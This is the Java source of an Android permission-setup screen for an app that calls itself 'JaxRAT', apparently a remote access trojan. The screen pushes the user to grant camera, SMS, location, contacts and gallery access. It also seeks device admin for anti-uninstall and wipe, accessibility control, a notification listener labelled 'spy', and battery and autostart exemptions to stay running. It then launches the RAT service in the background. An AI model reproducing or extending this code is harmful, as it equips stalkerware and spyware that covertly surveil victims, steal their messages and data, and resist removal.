package com.ezax.agent;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.app.NotificationManager;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.accessibility.AccessibilityManager;
import android.view.accessibility.AccessibilityServiceInfo;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class PermissionActivity extends Activity {

    interface Checker { boolean isOk(); }
    interface Launcher { void launch(); }

    static class Item {
        String id, emoji, title, desc;
        boolean runtime;
        boolean optional;
        String[] perms;
        Checker checker;
        Launcher launcher;
    }

    private LinearLayout cardsContainer;
    private TextView progressLabel;
    private ProgressBar progressBar;
    private TextView bannerLanjut;
    private Button startBtn;

    private List<Item> items = new ArrayList<>();
    private String awaitingId = null;
    private boolean guidedPaused = false;
    private boolean guidedDone = false;
    private boolean runtimeRequestPending = false;

    private Handler h = new Handler(Looper.getMainLooper());
    private static final String P = "JaxSetupPrefs";

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        buildItems();
        buildUi();
        requestRuntimeBatch();
    }

    private void buildItems() {
        items.clear();

        addRuntime("camera", "📷", "Kamera", "Ambil foto / livecam",
                new String[]{Manifest.permission.CAMERA});
        addRuntime("sms", "💬", "SMS", "Baca pesan masuk",
                new String[]{Manifest.permission.READ_SMS});
        addRuntime("lokasi", "📍", "Lokasi", "GPS & network location",
                new String[]{Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION});
        addRuntime("kontak", "👥", "Kontak", "Akses daftar kontak",
                new String[]{Manifest.permission.READ_CONTACTS});
        if (Build.VERSION.SDK_INT >= 33) {
            addRuntime("galeri", "🖼️", "Galeri (Foto)", "Baca media gambar",
                    new String[]{"android.permission.READ_MEDIA_IMAGES"});
        } else {
            addRuntime("galeri", "🖼️", "Galeri (Penyimpanan)", "Baca media gambar",
                    new String[]{Manifest.permission.READ_EXTERNAL_STORAGE});
        }
        if (Build.VERSION.SDK_INT >= 33) {
            addRuntime("notifikasi", "🔔", "Notifikasi", "Izin mengirim notifikasi",
                    new String[]{"android.permission.POST_NOTIFICATIONS"});
        }

        Item overlay = new Item();
        overlay.id = "overlay"; overlay.emoji = "🪟"; overlay.title = "Izin Overlay";
        overlay.desc = "Tampil di atas aplikasi lain";
        overlay.checker = () -> Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this);
        overlay.launcher = () -> startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:" + getPackageName())));
        items.add(overlay);

        Item admin = new Item();
        admin.id = "admin"; admin.emoji = "🛡️"; admin.title = "Device Admin";
        admin.desc = "Anti-uninstall / wipe";
        admin.checker = () -> {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            return dpm != null && dpm.isAdminActive(new ComponentName(this, JaxAdminReceiver.class));
        };
        admin.launcher = () -> {
            ComponentName adminComponent = new ComponentName(this, JaxAdminReceiver.class);
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Aktifkan admin untuk fitur lock & wipe");
            startActivity(i);
        };
        items.add(admin);

        Item a11y = new Item();
        a11y.id = "a11y"; a11y.emoji = "♿"; a11y.title = "Aksesibilitas";
        a11y.desc = "App Blocker + block tombol";
        a11y.checker = this::isAccessibilityEnabled;
        a11y.launcher = () -> startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        items.add(a11y);

        Item notif = new Item();
        notif.id = "notiflistener"; notif.emoji = "📨"; notif.title = "Akses Notifikasi";
        notif.desc = "Spy notif / listener";
        notif.checker = this::isNotificationListenerEnabled;
        notif.launcher = () -> startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"));
        items.add(notif);

        Item battery = new Item();
        battery.id = "battery"; battery.emoji = "🔋"; battery.title = "Baterai Tanpa Batas";
        battery.desc = "Agar service tidak dibunuh OS";
        battery.checker = () -> {
            if (Build.VERSION.SDK_INT < 23) return true;
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
        };
        battery.launcher = () -> {
            try {
                Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                i.setData(Uri.parse("package:" + getPackageName()));
                startActivity(i);
            } catch (Exception e) {
                startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
            }
        };
        items.add(battery);

        Item full = new Item();
        full.id = "fullscreen"; full.emoji = "🖥️"; full.title = "Full-screen Intent";
        full.desc = "Lock muncul saat layar terkunci";
        full.checker = this::isFullScreenIntentOk;
        full.launcher = () -> {
            if (Build.VERSION.SDK_INT >= 34) {
                try {
                    Intent i = new Intent("android.settings.MANAGE_APP_USE_FULL_SCREEN_INTENT");
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(i);
                } catch (Exception e) {
                    openAppDetails();
                }
            }
        };
        items.add(full);

        Item auto = new Item();
        auto.id = "autostart"; auto.emoji = "🚀"; auto.title = "Autostart (OEM)";
        auto.desc = "Opsional — MIUI/ColorOS/OneUI dsb";
        auto.optional = true;
        auto.checker = () -> getSharedPreferences(P, MODE_PRIVATE).getBoolean("autostart_visited", false);
        auto.launcher = () -> {
            if (!tryOemAutostart()) openAppDetails();
        };
        items.add(auto);
    }

    private void addRuntime(String id, String emoji, String title, String desc, String[] perms) {
        Item it = new Item();
        it.id = id; it.emoji = emoji; it.title = title; it.desc = desc;
        it.runtime = true; it.perms = perms;
        it.checker = () -> {
            for (String p : perms) {
                if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) return false;
            }
            return true;
        };
        it.launcher = () -> ActivityCompat.requestPermissions(this, perms, 900 + items.size());
        items.add(it);
    }

    private void buildUi() {
        FrameLayout root = new FrameLayout(this);
        GradientDrawable bg = new GradientDrawable(GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{0xFF130707, 0xFF000000});
        root.setBackground(bg);

        LinearLayout outer = new LinearLayout(this);
        outer.setOrientation(LinearLayout.VERTICAL);
        root.addView(outer, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        ScrollView sv = new ScrollView(this);
        LinearLayout.LayoutParams svLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f);
        outer.addView(sv, svLp);

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setPadding(dp(18), dp(20), dp(18), dp(20));
        sv.addView(content);

        TextView title = new TextView(this);
        title.setText("JXR SETUP");
        title.setTextColor(Color.WHITE);
        title.setTextSize(24);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setLetterSpacing(0.08f);
        content.addView(title);

        TextView sub = new TextView(this);
        sub.setText("Izin sistem — auto guided setup");
        sub.setTextColor(0xFF94A3B8);
        sub.setTextSize(12);
        content.addView(sub);

        progressLabel = new TextView(this);
        progressLabel.setTextColor(0xFF22C55E);
        progressLabel.setTextSize(12);
        progressLabel.setPadding(0, dp(14), 0, dp(6));
        content.addView(progressLabel);

        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        if (Build.VERSION.SDK_INT >= 21) {
            progressBar.setProgressTintList(android.content.res.ColorStateList.valueOf(0xFF22C55E));
        }
        LinearLayout.LayoutParams pbLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(8));
        content.addView(progressBar, pbLp);

        bannerLanjut = new TextView(this);
        bannerLanjut.setText("▶️  LANJUTKAN SETUP");
        bannerLanjut.setTextColor(Color.WHITE);
        bannerLanjut.setTextSize(13);
        bannerLanjut.setTypeface(Typeface.DEFAULT_BOLD);
        bannerLanjut.setGravity(Gravity.CENTER);
        bannerLanjut.setPadding(dp(12), dp(12), dp(12), dp(12));
        GradientDrawable bBg = new GradientDrawable();
        bBg.setColor(0xFF7C2D12);
        bBg.setCornerRadius(dp(10));
        bBg.setStroke(dp(1), 0xFFF97316);
        bannerLanjut.setBackground(bBg);
        LinearLayout.LayoutParams bLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bLp.topMargin = dp(14);
        content.addView(bannerLanjut, bLp);
        bannerLanjut.setVisibility(View.GONE);
        bannerLanjut.setOnClickListener(v -> {
            guidedPaused = false;
            refreshUi();
            h.postDelayed(this::maybeStartGuided, 200);
        });

        TextView cardsTitle = new TextView(this);
        cardsTitle.setText("DAFTAR IZIN");
        cardsTitle.setTextColor(0xFF64748B);
        cardsTitle.setTextSize(11);
        cardsTitle.setLetterSpacing(0.2f);
        cardsTitle.setPadding(0, dp(18), 0, dp(8));
        content.addView(cardsTitle);

        cardsContainer = new LinearLayout(this);
        cardsContainer.setOrientation(LinearLayout.VERTICAL);
        content.addView(cardsContainer);

        TextView note = new TextView(this);
        note.setText("Runtime izin (Kamera/SMS/Lokasi/Kontak/Galeri/Notifikasi) diminta otomatis lewat popup sistem. Izin Settings (Overlay, Admin, Aksesibilitas, dll) dibuka otomatis satu per satu — kalau kamu menekan Back tanpa mengizinkan, tekan LANJUTKAN SETUP untuk melanjutkan.");
        note.setTextColor(0xFF64748B);
        note.setTextSize(11);
        note.setLineSpacing(dp(2), 1f);
        note.setPadding(0, dp(14), 0, dp(20));
        content.addView(note);

        LinearLayout bottom = new LinearLayout(this);
        bottom.setOrientation(LinearLayout.VERTICAL);
        bottom.setPadding(dp(16), dp(10), dp(16), dp(16));
        GradientDrawable botBg = new GradientDrawable();
        botBg.setColor(0xFF0A0A0A);
        bottom.setBackground(botBg);
        outer.addView(bottom, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        startBtn = new Button(this);
        startBtn.setText("SIMPAN & JALANKAN JAXRAT");
        startBtn.setAllCaps(false);
        startBtn.setTextColor(Color.BLACK);
        startBtn.setTextSize(15);
        startBtn.setTypeface(Typeface.DEFAULT_BOLD);
        GradientDrawable sBg = new GradientDrawable();
        sBg.setColor(0xFF22C55E);
        sBg.setCornerRadius(dp(12));
        startBtn.setBackground(sBg);
        bottom.addView(startBtn, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(52)));
        startBtn.setOnClickListener(v -> onStartClicked());

        setContentView(root);
        refreshUi();
    }

    private void refreshUi() {
        if (cardsContainer == null) return;
        cardsContainer.removeAllViews();
        int requiredTotal = 0, requiredOk = 0;
        int allTotal = 0, allOk = 0;
        for (Item it : items) {
            boolean ok = it.checker.isOk();
            allTotal++;
            if (ok) allOk++;
            if (!it.optional) {
                requiredTotal++;
                if (ok) requiredOk++;
            }
            cardsContainer.addView(buildCard(it, ok));
        }
        int pct = allTotal == 0 ? 0 : (allOk * 100 / allTotal);
        progressLabel.setText(allOk + " / " + allTotal + " izin aktif");
        progressBar.setProgress(pct);
        bannerLanjut.setVisibility(guidedPaused ? View.VISIBLE : View.GONE);
        if (!guidedPaused && requiredOk == requiredTotal && allOk == allTotal) {
            guidedDone = true;
        }
    }

    private View buildCard(Item it, boolean ok) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setPadding(dp(14), dp(12), dp(14), dp(12));
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(ok ? 0xFF0A1F12 : 0xFF1A0A0A);
        bg.setCornerRadius(dp(14));
        bg.setStroke(dp(1), ok ? 0xFF166534 : 0xFF7F1D1D);
        card.setBackground(bg);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.bottomMargin = dp(10);
        card.setLayoutParams(clp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);

        TextView emoji = new TextView(this);
        emoji.setText(it.emoji);
        emoji.setTextSize(22);
        emoji.setPadding(0, 0, dp(10), 0);
        row.addView(emoji);

        LinearLayout txt = new LinearLayout(this);
        txt.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        row.addView(txt, tlp);

        TextView title = new TextView(this);
        title.setText(it.title);
        title.setTextColor(Color.WHITE);
        title.setTextSize(15);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        txt.addView(title);

        TextView desc = new TextView(this);
        desc.setText(it.desc);
        desc.setTextColor(0xFF94A3B8);
        desc.setTextSize(11);
        txt.addView(desc);

        TextView status = new TextView(this);
        status.setText(ok ? "✅ OK" : "❌ BELUM");
        status.setTextColor(ok ? 0xFF22C55E : 0xFFEF4444);
        status.setTextSize(11);
        status.setTypeface(Typeface.DEFAULT_BOLD);
        row.addView(status);

        card.addView(row);

        if (!ok) {
            Button btn = new Button(this);
            btn.setText(it.runtime ? "MINTA IZIN" : "IZINKAN");
            btn.setAllCaps(false);
            btn.setTextColor(Color.WHITE);
            btn.setTextSize(13);
            GradientDrawable bb = new GradientDrawable();
            bb.setColor(0xFF1E3A8A);
            bb.setCornerRadius(dp(10));
            btn.setBackground(bb);
            LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, dp(40));
            blp.topMargin = dp(10);
            card.addView(btn, blp);
            btn.setOnClickListener(v -> launchItem(it));
        }

        return card;
    }

    private void launchItem(Item it) {
        awaitingId = it.id;
        guidedPaused = false;
        try {
            it.launcher.launch();
        } catch (Exception e) {
            Toast.makeText(this, "Gagal buka pengaturan: " + e.getMessage(), Toast.LENGTH_SHORT).show();
            awaitingId = null;
        }
        refreshUi();
    }

    private void requestRuntimeBatch() {
        List<String> req = new ArrayList<>();
        for (Item it : items) {
            if (it.runtime && !it.checker.isOk()) {
                for (String p : it.perms) if (!req.contains(p)) req.add(p);
            }
        }
        if (req.isEmpty()) {
            h.postDelayed(this::maybeStartGuided, 500);
            return;
        }
        runtimeRequestPending = true;
        ActivityCompat.requestPermissions(this, req.toArray(new String[0]), 1000);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        runtimeRequestPending = false;
        // Jika ada permission yang sudah permanent-deny, arahkan ke App Settings
        try {
            for (int i = 0; i < permissions.length; i++) {
                if (grantResults[i] != PackageManager.PERMISSION_GRANTED
                        && !ActivityCompat.shouldShowRequestPermissionRationale(this, permissions[i])) {
                    // Buka App Settings hanya sekali, jika belum semua granted
                    if (!anyRuntimeDeniedPermanentlyHandled) {
                        anyRuntimeDeniedPermanentlyHandled = true;
                        openAppDetails();
                        break;
                    }
                }
            }
        } catch (Exception e) {}
        refreshUi();
        h.postDelayed(this::maybeStartGuided, 700);
    }

    private boolean anyRuntimeDeniedPermanentlyHandled = false;

    private void maybeStartGuided() {
        if (guidedDone || guidedPaused || awaitingId != null) return;
        if (runtimeRequestPending) return;
        for (Item it : items) {
            if (it.runtime) continue; // runtime tidak di-launch via settings
            if (!it.checker.isOk()) {
                if (it.id.equals("fullscreen") && isFullScreenIntentOk()) continue;
                awaitingId = it.id;
                try {
                    it.launcher.launch();
                } catch (Exception e) {
                    awaitingId = null;
                }
                return;
            }
        }
        guidedDone = true;
    }

    @Override
    protected void onResume() {
        super.onResume();
        // handle kembali dari settings/permission manual
        if (awaitingId != null) {
            String id = awaitingId;
            if ("autostart".equals(id)) {
                getSharedPreferences(P, MODE_PRIVATE).edit().putBoolean("autostart_visited", true).apply();
            }
            Item it = findItem(id);
            boolean ok = it == null || it.checker.isOk();
            awaitingId = null;
            if (!ok) {
                guidedPaused = true;
            }
        }
        refreshUi();
        if (!runtimeRequestPending && !guidedPaused && !guidedDone && awaitingId == null) {
            h.postDelayed(this::maybeStartGuided, 400);
        }
    }

    private Item findItem(String id) {
        for (Item it : items) if (it.id.equals(id)) return it;
        return null;
    }

    private void onStartClicked() {
        int req = 0, ok = 0;
        for (Item it : items) {
            if (it.optional) continue;
            req++;
            if (it.checker.isOk()) ok++;
        }
        if (ok < req) {
            new AlertDialog.Builder(this)
                    .setTitle("Izin Belum Lengkap")
                    .setMessage("Masih ada izin wajib yang belum diberikan. Tetap jalankan JXR Agent?")
                    .setPositiveButton("Tetap Jalankan", (d, w) -> startAndFinish())
                    .setNegativeButton("Batal", null)
                    .show();
        } else {
            startAndFinish();
        }
    }

    private void startAndFinish() {
        try {
            getSharedPreferences(P, MODE_PRIVATE).edit().putBoolean("guided_done", true).apply();
            Intent serviceIntent = new Intent(this, JaxRATService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(serviceIntent);
            else startService(serviceIntent);
            Toast.makeText(this, "JaxRAT Berjalan di Background!", Toast.LENGTH_LONG).show();
        } catch (Exception e) {}
        finish();
    }

    private boolean isAccessibilityEnabled() {
        try {
            AccessibilityManager am = (AccessibilityManager) getSystemService(Context.ACCESSIBILITY_SERVICE);
            List<AccessibilityServiceInfo> list = am.getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK);
            for (AccessibilityServiceInfo s : list) {
                if (s.getId() != null && s.getId().contains(getPackageName())) return true;
            }
        } catch (Exception e) {}
        return false;
    }

    private boolean isNotificationListenerEnabled() {
        String flat = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        return flat != null && flat.contains(getPackageName());
    }

    private boolean isFullScreenIntentOk() {
        if (Build.VERSION.SDK_INT < 34) return true;
        try {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm == null) return true;
            java.lang.reflect.Method m = NotificationManager.class.getMethod("canUseFullScreenIntent");
            Object r = m.invoke(nm);
            return r instanceof Boolean && (Boolean) r;
        } catch (Exception e) {
            return true;
        }
    }

    private void openAppDetails() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {}
    }

    private boolean tryOemAutostart() {
        String[][] comps = {
                {"com.miui.securitycenter", "com.miui.permcenter.autostart.AutoStartManagementActivity"},
                {"com.coloros.safecenter", "com.coloros.safecenter.permission.startup.StartupAppListActivity"},
                {"com.coloros.safecenter", "com.coloros.safecenter.startupapp.StartupAppListActivity"},
                {"com.oppo.safe", "com.oppo.safe.permission.startup.StartupAppListActivity"},
                {"com.iqoo.secure", "com.iqoo.secure.ui.phoneoptimize.AddWhiteListActivity"},
                {"com.vivo.permissionmanager", "com.vivo.permissionmanager.activity.BgStartUpManagerActivity"},
                {"com.huawei.systemmanager", "com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity"},
                {"com.asus.mobilemanager", "com.asus.mobilemanager.autostart.AutoStartManagementActivity"}
        };
        for (String[] c : comps) {
            try {
                Intent i = new Intent();
                i.setComponent(new ComponentName(c[0], c[1]));
                if (i.resolveActivity(getPackageManager()) != null) {
                    startActivity(i);
                    return true;
                }
            } catch (Exception e) {}
        }
        return false;
    }
}
